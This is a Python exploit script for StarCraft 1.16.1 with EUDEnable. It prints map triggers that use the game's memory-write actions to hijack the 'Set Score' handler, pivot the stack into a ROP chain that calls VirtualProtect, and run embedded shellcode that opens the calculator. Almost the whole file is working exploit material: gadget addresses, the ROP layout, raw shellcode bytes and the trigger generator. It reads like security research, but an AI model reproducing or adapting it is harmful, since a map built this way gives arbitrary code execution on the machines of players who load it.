#!/usr/bin/env python3

import struct
from pwn import *

context(os='windows', arch='x86')

print("""
Exploit for Starcraft 1.16.1 with EUDEnable

Create a scx map using ScmDraft 2 containing the following triggers:
""")

shellcode = asm('nop; '*40)
# Pop calc shellcode
shellcode = "\x31\xdb\x64\x8b\x7b\x30\x8b\x7f\x0c\x8b\x7f\x1c\x8b\x47\x08\x8b\x77\x20\x8b\x3f\x80\x7e\x0c\x33\x75\xf2\x89\xc7\x03\x78\x3c\x8b\x57\x78\x01\xc2\x8b\x7a\x20\x01\xc7\x89\xdd\x8b\x34\xaf\x01\xc6\x45\x81\x3e\x43\x72\x65\x61\x75\xf2\x81\x7e\x08\x6f\x63\x65\x73\x75\xe9\x8b\x7a\x24\x01\xc7\x66\x8b\x2c\x6f\x8b\x7a\x1c\x01\xc7\x8b\x7c\xaf\xfc\x01\xc7\x89\xd9\xb1\xff\x53\xe2\xfd\x68\x63\x61\x6c\x63\x89\xe2\x52\x52\x53\x53\x53\x53\x53\x53\x52\x53\xff\xd7"
shellcode = shellcode.ljust((len(shellcode)+4)&0b111111100, '\x00')
ADDR_DATA = 0x0050C000

# Testing
ADDR_GADGET_PROCESS_EXIT = 0x00406513 # Works
ADDR_GADGET_RET = 0x0040650B # Works
ADDR_VICTORY_STATUS = 0x0058D700 # MemoryAddr(0x0058d700, Set To, 0x00000003); // Win

# rp++ -f StarCraft.exe -r3 --unique  | egrep 'call\W+\[0x005'
# 0x0040ccb3: push  [0x0050C63C] ; call  [0x0051BC08] ;  \xff\x35\x3c\xc6\x50\x00\xff\x15\x08\xbc\x51\x00 (1 found)
ADDR_GADGET_CALL_ARG0 = 0x0040ccb3
ADDR_GADGET_CALL_ARG0_ARG = 0x0050C63C
ADDR_GADGET_CALL_ARG0_DST = 0x0051BC08
# 0x00469c72: pop ecx ; add al, 0x89 ; pop esp ; retn 0x8904 ;  \x59\x04\x89\x5c\xc2\x04\x89 (2 found)
ADDR_GADGET_STACK_SET = 0x00469c72
GADGET_STACK_SET_OFFSET = 0x8904+4
ADDR_FAKE_STACK = 0x6DD000
# 0x0040660e: jmp  [eax] ;  \xff\x20 (14 found)
ADDR_GADGET_JMP_DEAX = 0x0040660e
# 0x00405cd2: pop eax ; ret  ;  \x58\xc3 (11 found)
ADDR_GADGET_POP_EAX = 0x00405cd2
ADDR_VIRTUALPROTECT_PTR = 0x004FE0F0
# 0x00469d5f: add esp, 0x0C ; pop esi ; ret  ;  \x83\xc4\x0c\x5e\xc3 (4 found)
ADDR_GADGET_POP4 = 0x00469d5f


TRIGGER_TPL = """
Trigger("%s"){
Conditions:
	%s

Actions:
	%s
}

//-----------------------------------------------------------------//
"""

# Part 0: Read MZ header and print message
mz_magic = struct.unpack('<I', bytes.fromhex("4D 5A 90 00"))[0]
condition = """
MemoryAddr(%#010x, Exactly, %#010x);
""".strip() % (0x00400000, mz_magic)

action = """
Display Text Message(Always Display, "MZ Header found");
""".strip()

print(TRIGGER_TPL % ("All players", condition, action))


# Part 1: Overwrite "Set Score" handler and trigger "Set Score" action
condition = """Always();"""
addr_set_score_action = 0x00512800 + 27*4
action = """
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
MemoryAddr(%#010x, Set To, %#010x);
Set Switch("Switch1", set);
""".strip() % (
    # Set up fake stack
    ADDR_GADGET_CALL_ARG0_ARG, ADDR_FAKE_STACK - GADGET_STACK_SET_OFFSET,
    ADDR_GADGET_CALL_ARG0_DST, ADDR_GADGET_STACK_SET,
    ADDR_FAKE_STACK - GADGET_STACK_SET_OFFSET, ADDR_GADGET_RET,
    
    # VirtualProtect
    ADDR_FAKE_STACK + 0*4, ADDR_GADGET_POP_EAX,
    ADDR_FAKE_STACK + 1*4, ADDR_VIRTUALPROTECT_PTR,
    ADDR_FAKE_STACK + 2*4, ADDR_GADGET_JMP_DEAX,    # jmp VirtualProtect
    ADDR_FAKE_STACK + 3*4, ADDR_GADGET_RET,         # ret      ----------
    ADDR_FAKE_STACK + 4*4, ADDR_DATA,               # lpAddress         |
    ADDR_FAKE_STACK + 5*4, 0x1D2000,                # dwSize            |
    ADDR_FAKE_STACK + 6*4, 0x40,                    # flNewProtect      |
    ADDR_FAKE_STACK + 7*4, ADDR_FAKE_STACK,         # lpflOldProtect    |
                                                    #                   |
    ADDR_FAKE_STACK + 8*4, ADDR_FAKE_STACK + 9*4,   # Ret to shellcode <|    
)

print(TRIGGER_TPL % ("All players", condition, action))

# Part 2: Write shellcode
condition = """Always();"""
action = ""
for i in range(0, len(shellcode), 4):
    action += "MemoryAddr(%#010x, Set To, %#010x);\n" % (ADDR_FAKE_STACK + 9*4 + i, u32(shellcode[i:i+4]))
action += 'Set Switch("Switch2", set);\n'

print(TRIGGER_TPL % ("All players", condition, action))

# Part 3: Trigger exploit
condition = """
Always();
Switch("Switch2", Set);
""".strip()

# Overwrite "Set Score" handler and trigger "Set Score" action
addr_set_score_action = 0x00512800 + 27*4
addr_leaderboard_kills = 0x00512800 + 20*4
action = """
MemoryAddr(%#010x, Set To, %#010x);
Leader Board Kills("a", "Terran Marine");
Set Switch("Switch3", set);
""".strip() % (addr_leaderboard_kills, ADDR_GADGET_CALL_ARG0)

print(TRIGGER_TPL % ("All players", condition, action))


"""
# Trash, no longer relevant

ADDR_FAKE_STACK1 = 0x1b85f
ADDR_FAKE_STACK1_ALIGNED = ADDR_FAKE_STACK1 & 0xFFFFFFF0

# 0019FE00  005386DF  starcraft.eudenable.005386DF
ADDR_FAKE_STACK2 = 0x005386DF
ADDR_FAKE_STACK2_ALIGNED = ADDR_FAKE_STACK2 & 0xFFFFFFF0

# 0x004a5e66 : mov esp, 0x6d5b ; ret
ADDR_GADGET_ESP1 = 0x004a5e66
# 0x0049c193 : mov esp, 0x1b85f ; add byte ptr [eax], al ; pop esi ; ret
ADDR_GADGET_ESP2 = 0x0049c193
# 0x00408adc : inc esp ; and al, 4 ; ret
ADDR_GADGET_INC_ESP = 0x00408adc
# 0x0040591f: add esp, 0x48 ; ret  ;  \x83\xc4\x48\xc3 (1 found)
ADDR_GADGET_INC_ESP2 = 0x0040591f
"""
